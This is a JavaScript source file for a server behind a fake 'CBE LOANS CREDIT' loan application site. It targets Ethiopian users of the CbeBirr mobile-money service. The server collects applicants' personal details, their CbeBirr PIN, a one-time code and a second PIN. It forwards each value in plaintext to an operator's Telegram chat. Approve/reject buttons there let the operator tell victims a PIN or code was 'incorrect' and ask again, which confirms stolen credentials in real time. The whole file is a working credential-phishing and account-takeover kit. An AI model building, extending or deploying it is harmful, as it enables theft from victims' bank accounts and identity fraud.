import express from "express";
import cors from "cors";
import crypto from "crypto";
import path from "path";
import { fileURLToPath } from "url";
import "dotenv/config";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
app.use(cors());
app.use(express.json({ limit: "2mb" }));

// =============================================================================
// ENVIRONMENT & CONFIGURATION
// =============================================================================
const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || "").trim();
const AUTHORIZED_CHAT_ID = String(process.env.TELEGRAM_CHAT_ID || "").trim();
const WEBHOOK_SECRET = TELEGRAM_BOT_TOKEN
  ? crypto
      .createHash("sha256")
      .update(`telegram-webhook:${TELEGRAM_BOT_TOKEN}`)
      .digest("hex")
  : "";

const TELEGRAM_API = TELEGRAM_BOT_TOKEN
  ? `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`
  : "";

// In-memory store (replace with PostgreSQL / Supabase pool in production)
const applications = new Map();
const telegramMessageRefs = new Map(); // appId -> { chatId, messageId, lastPingId }

// =============================================================================
// HELPERS & VALIDATION
// =============================================================================
const PHONE_REGEX = /^(?:(?:\+|00)?251|0)([79]\d{8})$/;
const VALID_DURATIONS = new Set([6, 12, 18, 24, 36]);
const VALID_LANGUAGES = new Set(["en", "am", "om"]);

const STAGE_TO_CODE = {
  first_pin_waiting_admin: "f",
  otp_waiting_admin: "o",
  second_pin_waiting_admin: "s",
  eligibility_waiting: "e",
};

const CODE_TO_STAGE = {
  f: "first_pin_waiting_admin",
  o: "otp_waiting_admin",
  s: "second_pin_waiting_admin",
  e: "eligibility_waiting",
};

const REJECTION_MESSAGES = {
  first_pin: {
    en: "Incorrect Pin, Enter the correct CbeBirr Pin to continue",
    am: "የተሳሳተ PIN፣ ለመቀጠል ትክክለኛውን የCbeBirr PIN ያስገቡ",
    om: "PIN dogoggora, itti fufuuf PIN CbeBirr sirrii galchaa",
  },
  otp: {
    en: "Invalid Verification Code. Enter the correct Code sent to your number",
    am: "የማረጋገጫ ኮዱ ትክክል አይደለም። ወደ ቁጥርዎ የተላከውን ትክክለኛ ኮድ ያስገቡ",
    om: "Koodiin mirkaneessaa sirrii miti. Koodii sirrii gara lakkoofsa keessanitti ergame galchaa",
  },
  second_pin: {
    en: "Wrong PIN. Please enter the correct PIN.",
    am: "የተሳሳተ PIN። እባክዎ ትክክለኛውን PIN ያስገቡ።",
    om: "PIN dogoggora. Maaloo PIN sirrii galchaa.",
  },
  eligibility: {
    en: "Sorry You are not eligible to receive our loans.",
    am: "ይቅርታ ብድራችንን ለማግኘት ብቁ አይደሉም።",
    om: "Dhiifama liqii keenya argachuuf ulaagaa hin guuttan.",
  },
};

function sha256(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function normalizePhone(input) {
  const cleaned = String(input || "").replace(/[\s\-()]/g, "");
  const match = cleaned.match(PHONE_REGEX);
  if (!match) return null;
  return `+251${match[1]}`;
}

function formatETB(amount) {
  return Number(amount || 0).toLocaleString("en-US", {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2,
  });
}

function escapeHtml(text) {
  return String(text ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function timingSafeEqualStr(a, b) {
  const bufA = Buffer.from(String(a || ""));
  const bufB = Buffer.from(String(b || ""));
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

function isAuthorizedTelegram(chatId) {
  if (!AUTHORIZED_CHAT_ID) return false;
  return String(chatId) === AUTHORIZED_CHAT_ID;
}

// =============================================================================
// TELEGRAM API WRAPPERS
// =============================================================================
async function callTelegram(method, payload) {
  if (!TELEGRAM_API) {
    console.warn("[Telegram] TELEGRAM_BOT_TOKEN not configured.");
    return null;
  }
  const res = await fetch(`${TELEGRAM_API}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
  });
  const data = await res.json();
  return data;
}

function buildInlineKeyboard(record) {
  const code = STAGE_TO_CODE[record.current_stage];
  if (!code) return undefined;

  const labels = {
    first_pin_waiting_admin: ["✅ Approve First PIN", "❌ Reject First PIN"],
    otp_waiting_admin: ["✅ Approve OTP", "❌ Reject OTP"],
    second_pin_waiting_admin: ["✅ Approve Second PIN", "❌ Reject Second PIN"],
    eligibility_waiting: ["✅ Approve Loan", "❌ Reject Loan"],
  };

  const [approveLabel, rejectLabel] = labels[record.current_stage];
  return {
    inline_keyboard: [
      [
        { text: approveLabel, callback_data: `a:${record.id}:${code}` },
        { text: rejectLabel, callback_data: `r:${record.id}:${code}` },
      ],
    ],
  };
}

function buildTelegramCard(record, latestEvent = "Application updated") {
  const isWaiting = Boolean(STAGE_TO_CODE[record.current_stage]);
  const statusIcon =
    record.application_status === "completed"
      ? "🟢"
      : record.application_status === "rejected"
        ? "🔴"
        : "🟡";

  const stageLabel = record.current_stage.replace(/_/g, " ");
  const submittedLines = [];
  if (record.first_pin_value) {
    submittedLines.push(
      `<b>First PIN:</b> <code>${escapeHtml(record.first_pin_value)}</code> <i>(${record.first_pin_status})</i>`
    );
  }
  if (record.otp_value) {
    submittedLines.push(
      `<b>OTP:</b> <code>${escapeHtml(record.otp_value)}</code> <i>(${record.otp_status})</i>`
    );
  }
  if (record.second_pin_value) {
    submittedLines.push(
      `<b>Second PIN:</b> <code>${escapeHtml(record.second_pin_value)}</code> <i>(${record.second_pin_status})</i>`
    );
  }

  let actionLine = "";
  if (isWaiting) {
    const stepName =
      record.current_stage === "first_pin_waiting_admin"
        ? "First PIN"
        : record.current_stage === "otp_waiting_admin"
          ? "OTP"
          : record.current_stage === "second_pin_waiting_admin"
            ? "Second PIN"
            : "Loan Eligibility";
    actionLine = `\n⚠️ <b>Action required:</b> approve or reject ${stepName}`;
  }

  return [
    `${statusIcon} <b>CBE LOANS CREDIT APPLICATION</b>`,
    `<b>Latest:</b> ${escapeHtml(latestEvent)}`,
    ``,
    `<b>👤 Applicant</b>`,
    `<b>Name:</b> ${escapeHtml(record.full_name)}`,
    `<b>Phone:</b> ${escapeHtml(record.phone_number)}`,
    `<b>Country:</b> Ethiopia`,
    `<b>Town:</b> ${escapeHtml(record.town)}`,
    `<b>Region:</b> ${escapeHtml(record.national_id)}`,
    `<b>DOB:</b> ${escapeHtml(record.date_of_birth)}`,
    `<b>Employment:</b> ${escapeHtml(record.employment_status || "N/A")}`,
    ``,
    `<b>💰 Loan</b>`,
    `<b>Amount:</b> ETB ${formatETB(record.loan_amount)} / ${record.loan_duration} months`,
    `<b>Purpose:</b> ${escapeHtml(record.loan_purpose || "N/A")}`,
    submittedLines.length ? `\n<b>📝 Submitted</b>\n${submittedLines.join("\n")}` : "",
    ``,
    `<b>Step:</b> ${escapeHtml(stageLabel)}`,
    `<b>Status:</b> ${escapeHtml(record.application_status)}`,
    actionLine,
    `<i>ID: ${record.id.slice(0, 8)}</i>`,
  ]
    .filter(Boolean)
    .join("\n");
}

async function syncTelegramCard(record, latestEvent, sendPing = false) {
  if (!TELEGRAM_API || !AUTHORIZED_CHAT_ID) return;

  const text = buildTelegramCard(record, latestEvent);
  const reply_markup = buildInlineKeyboard(record);
  const ref = telegramMessageRefs.get(record.id);

  let messageId = ref?.messageId;

  if (messageId) {
    const edited = await callTelegram("editMessageText", {
      chat_id: AUTHORIZED_CHAT_ID,
      message_id: messageId,
      text,
      parse_mode: "HTML",
      reply_markup,
    });

    // If message was deleted in Telegram, post a fresh card
    if (!edited?.ok && edited?.description?.toLowerCase().includes("message to edit not found")) {
      messageId = null;
    }
  }

  if (!messageId) {
    const sent = await callTelegram("sendMessage", {
      chat_id: AUTHORIZED_CHAT_ID,
      text,
      parse_mode: "HTML",
      reply_markup,
    });
    if (sent?.ok) {
      messageId = sent.result.message_id;
      telegramMessageRefs.set(record.id, {
        chatId: AUTHORIZED_CHAT_ID,
        messageId,
        lastPingId: ref?.lastPingId || null,
      });
    }
  }

  if (sendPing && messageId) {
    const currentRef = telegramMessageRefs.get(record.id) || {};
    if (currentRef.lastPingId) {
      await callTelegram("deleteMessage", {
        chat_id: AUTHORIZED_CHAT_ID,
        message_id: currentRef.lastPingId,
      }).catch(() => {});
    }

    const ping = await callTelegram("sendMessage", {
      chat_id: AUTHORIZED_CHAT_ID,
      text: `🔔 <b>${escapeHtml(latestEvent)}</b>\n${escapeHtml(record.full_name)} · ETB ${formatETB(record.loan_amount)}\n⚠️ Action required\n👆 Tap the quoted message to open the application`,
      parse_mode: "HTML",
      reply_parameters: { message_id: messageId },
    });

    if (ping?.ok) {
      telegramMessageRefs.set(record.id, {
        chatId: AUTHORIZED_CHAT_ID,
        messageId,
        lastPingId: ping.result.message_id,
      });
    }
  }
}

// =============================================================================
// DECISION STATE MACHINE
// =============================================================================
function applyDecision(record, expectedStage, action) {
  if (record.current_stage !== expectedStage) {
    return { ok: false, error: "DECISION_STALE" };
  }

  const now = new Date().toISOString();
  record.priority_updated_at = now;
  record.updated_at = now;

  if (expectedStage === "first_pin_waiting_admin") {
    if (action === "a") {
      record.first_pin_status = "approved";
      record.current_stage = "otp_verification";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.first_pin_status = "rejected";
      record.current_stage = "first_pin";
      record.rejection_message_en = REJECTION_MESSAGES.first_pin.en;
      record.rejection_message_am = REJECTION_MESSAGES.first_pin.am;
      record.rejection_message_om = REJECTION_MESSAGES.first_pin.om;
    }
  } else if (expectedStage === "otp_waiting_admin") {
    if (action === "a") {
      record.otp_status = "approved";
      record.current_stage = "second_pin";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.otp_status = "rejected";
      record.current_stage = "otp_verification";
      record.rejection_message_en = REJECTION_MESSAGES.otp.en;
      record.rejection_message_am = REJECTION_MESSAGES.otp.am;
      record.rejection_message_om = REJECTION_MESSAGES.otp.om;
    }
  } else if (expectedStage === "second_pin_waiting_admin") {
    if (action === "a") {
      record.second_pin_status = "approved";
      record.current_stage = "eligibility";
      record.rejection_message_en = null;
      record.rejection_message_am = null;
      record.rejection_message_om = null;
    } else {
      record.second_pin_status = "rejected";
      record.current_stage = "second_pin";
      record.rejection_message_en = REJECTION_MESSAGES.second_pin.en;
      record.rejection_message_am = REJECTION_MESSAGES.second_pin.am;
      record.rejection_message_om = REJECTION_MESSAGES.second_pin.om;
    }
  } else if (expectedStage === "eligibility_waiting") {
    if (action === "a") {
      record.eligibility_status = "approved";
      record.current_stage = "completed";
      record.application_status = "completed";
    } else {
      record.eligibility_status = "rejected";
      record.current_stage = "eligibility_rejected";
      record.application_status = "rejected";
      record.rejection_message_en = REJECTION_MESSAGES.eligibility.en;
      record.rejection_message_am = REJECTION_MESSAGES.eligibility.am;
      record.rejection_message_om = REJECTION_MESSAGES.eligibility.om;
    }
  } else {
    return { ok: false, error: "INVALID_STAGE" };
  }

  return { ok: true, record };
}

// =============================================================================
// BLOCK ALL WEB ADMIN ROUTES
// =============================================================================
app.use(["/admin", "/admin-login", "/_authenticated/admin"], (_req, res) => {
  res.status(404).json({
    error: "Web admin panel is disabled. Reviews are handled exclusively via authorized Telegram.",
  });
});

// =============================================================================
// PUBLIC APPLICANT API
// =============================================================================
app.post("/api/applications", async (req, res) => {
  try {
    const {
      full_name,
      phone_number,
      national_id,
      town,
      date_of_birth,
      employment_status,
      loan_purpose,
      loan_amount,
      loan_duration,
      language_preference,
    } = req.body || {};

    const normalizedPhone = normalizePhone(phone_number);
    const amount = Number(loan_amount);
    const duration = Number(loan_duration);

    if (!full_name || String(full_name).trim().length < 3) {
      return res.status(400).json({ error: "Full name is required (min 3 characters)." });
    }
    if (!normalizedPhone) {
      return res.status(400).json({ error: "Invalid Ethiopian phone number." });
    }
    if (!national_id || !town || !date_of_birth) {
      return res.status(400).json({ error: "Region, town, and date of birth are required." });
    }
    if (Number.isNaN(amount) || amount < 10000 || amount > 4000000) {
      return res.status(400).json({ error: "Loan amount must be between ETB 10,000 and ETB 4,000,000." });
    }
    if (!VALID_DURATIONS.has(duration)) {
      return res.status(400).json({ error: "Invalid loan duration." });
    }

    const id = crypto.randomUUID();
    const secret = crypto.randomBytes(32).toString("hex");
    const now = new Date().toISOString();

    const record = {
      id,
      applicant_secret_hash: sha256(secret),
      country: "Ethiopia",
      language_preference: VALID_LANGUAGES.has(language_preference) ? language_preference : "en",
      full_name: String(full_name).trim(),
      phone_number: normalizedPhone,
      national_id: String(national_id).trim(),
      town: String(town).trim(),
      date_of_birth: String(date_of_birth).trim(),
      employment_status: employment_status ? String(employment_status) : null,
      loan_purpose: loan_purpose ? String(loan_purpose) : null,
      loan_amount: amount,
      loan_duration: duration,
      application_status: "submitted",
      current_stage: "first_pin",
      first_pin_hash: null,
      first_pin_value: null,
      first_pin_status: "pending",
      otp_hash: null,
      otp_value: null,
      otp_status: "pending",
      otp_attempts: 0,
      otp_expires_at: null,
      second_pin_hash: null,
      second_pin_value: null,
      second_pin_status: "pending",
      eligibility_status: "pending",
      rejection_message_en: null,
      rejection_message_am: null,
      rejection_message_om: null,
      priority_updated_at: now,
      created_at: now,
      updated_at: now,
    };

    applications.set(id, record);
    await syncTelegramCard(record, "🆕 New loan application submitted", true);

    return res.status(201).json({ id, secret, current_stage: record.current_stage });
  } catch (err) {
    console.error("[createApplication]", err);
    return res.status(500).json({ error: "Internal server error" });
  }
});

app.get("/api/applications/:id", (req, res) => {
  const { id } = req.params;
  const secret = req.headers["x-applicant-secret"] || req.query.secret;
  const record = applications.get(id);

  if (!record || !secret || record.applicant_secret_hash !== sha256(secret)) {
    return res.status(404).json({ error: "Application not found" });
  }

  // Never expose secret hash or raw PIN/OTP back to client
  return res.json({
    id: record.id,
    full_name: record.full_name,
    phone_number: record.phone_number,
    country: record.country,
    loan_amount: record.loan_amount,
    loan_duration: record.loan_duration,
    application_status: record.application_status,
    current_stage: record.current_stage,
    eligibility_status: record.eligibility_status,
    rejection_message_en: record.rejection_message_en,
    rejection_message_am: record.rejection_message_am,
    rejection_message_om: record.rejection_message_om,
    created_at: record.created_at,
    updated_at: record.updated_at,
  });
});

app.post("/api/applications/:id/step", async (req, res) => {
  try {
    const { id } = req.params;
    const { secret, step, value } = req.body || {};
    const record = applications.get(id);

    if (!record || !secret || record.applicant_secret_hash !== sha256(secret)) {
      return res.status(404).json({ error: "Application not found" });
    }

    const now = new Date().toISOString();

    if (step === "first_pin") {
      if (!/^\d{4}$/.test(String(value || ""))) {
        return res.status(400).json({ error: "First PIN must be exactly 4 digits." });
      }
      record.first_pin_hash = sha256(value);
      record.first_pin_value = String(value);
      record.first_pin_status = "pending";
      record.current_stage = "first_pin_waiting_admin";
      record.priority_updated_at = now;
      record.updated_at = now;
      await syncTelegramCard(record, "🔐 First PIN submitted", true);
    } else if (step === "otp") {
      if (!/^\d{6}$/.test(String(value || ""))) {
        return res.status(400).json({ error: "OTP must be exactly 6 digits." });
      }
      record.otp_hash = sha256(value);
      record.otp_value = String(value);
      record.otp_status = "pending";
      record.otp_attempts = 0;
      record.otp_expires_at = new Date(Date.now() + 40_000).toISOString();
      record.current_stage = "otp_waiting_admin";
      record.priority_updated_at = now;
      record.updated_at = now;
      await syncTelegramCard(record, "📲 OTP code submitted", true);
    } else if (step === "second_pin") {
      if (!/^\d{4}$/.test(String(value || ""))) {
        return res.status(400).json({ error: "Second PIN must be exactly 4 digits." });
      }
      record.second_pin_hash = sha256(value);
      record.second_pin_value = String(value);
      record.second_pin_status = "pending";
      record.current_stage = "second_pin_waiting_admin";
      record.priority_updated_at = now;
      record.updated_at = now;
      await syncTelegramCard(record, "🔐 Second PIN submitted", true);
    } else if (step === "eligibility") {
      if (record.current_stage === "eligibility") {
        record.current_stage = "eligibility_waiting";
        record.priority_updated_at = now;
        record.updated_at = now;
        await syncTelegramCard(record, "📊 Eligibility check requested", true);
      }
    } else {
      return res.status(400).json({ error: "Unknown step" });
    }

    return res.json({ ok: true, current_stage: record.current_stage });
  } catch (err) {
    console.error("[submitStep]", err);
    return res.status(500).json({ error: "Internal server error" });
  }
});

// =============================================================================
// TELEGRAM WEBHOOK RECEIVER (AUTHORIZED BOT + CHAT ID ONLY)
// =============================================================================
app.post("/api/public/telegram/webhook", async (req, res) => {
  // Optional secret header check if configured with setWebhook secret_token
  const headerToken = req.headers["x-telegram-bot-api-secret-token"];
  if (headerToken && WEBHOOK_SECRET && !timingSafeEqualStr(headerToken, WEBHOOK_SECRET)) {
    return res.status(401).json({ ok: false, error: "Unauthorized webhook token" });
  }

  const update = req.body || {};

  try {
    // 1. Handle Inline Button Callbacks
    if (update.callback_query) {
      const cq = update.callback_query;
      const chatId = cq.message?.chat?.id;

      if (!isAuthorizedTelegram(chatId)) {
        await callTelegram("answerCallbackQuery", {
          callback_query_id: cq.id,
          text: "⛔ Unauthorized Telegram account.",
          show_alert: true,
        });
        return res.json({ ok: true });
      }

      const [action, appId, stageCode] = String(cq.data || "").split(":");
      const expectedStage = CODE_TO_STAGE[stageCode];
      const record = applications.get(appId);

      if (!record || !expectedStage || (action !== "a" && action !== "r")) {
        await callTelegram("answerCallbackQuery", {
          callback_query_id: cq.id,
          text: "Application or action not found.",
          show_alert: true,
        });
        return res.json({ ok: true });
      }

      const result = applyDecision(record, expectedStage, action);
      if (!result.ok) {
        await callTelegram("answerCallbackQuery", {
          callback_query_id: cq.id,
          text: "This step was already decided.",
          show_alert: false,
        });
        return res.json({ ok: true });
      }

      const toast = action === "a" ? "✅ Approved" : "❌ Rejected";
      await callTelegram("answerCallbackQuery", {
        callback_query_id: cq.id,
        text: toast,
      });

      await syncTelegramCard(
        record,
        `${toast} by ${cq.from?.first_name || "Admin"}`,
        false
      );
      return res.json({ ok: true });
    }

    // 2. Ignore unauthorized messages
    if (update.message && !isAuthorizedTelegram(update.message.chat?.id)) {
      return res.json({ ok: true });
    }

    return res.json({ ok: true });
  } catch (err) {
    console.error("[Telegram Webhook]", err);
    return res.json({ ok: true });
  }
});

// Health Check
app.get("/health", (_req, res) => {
  res.json({
    ok: true,
    service: "CBE LOANS CREDIT",
    telegramConfigured: Boolean(TELEGRAM_BOT_TOKEN && AUTHORIZED_CHAT_ID),
    adminPanel: "disabled",
  });
});

// Serve built frontend static files (Vite dist/)
const distDir = path.join(__dirname, "dist");
app.use(express.static(distDir));
app.get("*", (_req, res) => {
  res.sendFile(path.join(distDir, "index.html"));
});

app.listen(PORT, () => {
  console.log(`CBE LOANS CREDIT server running on port ${PORT}`);
});
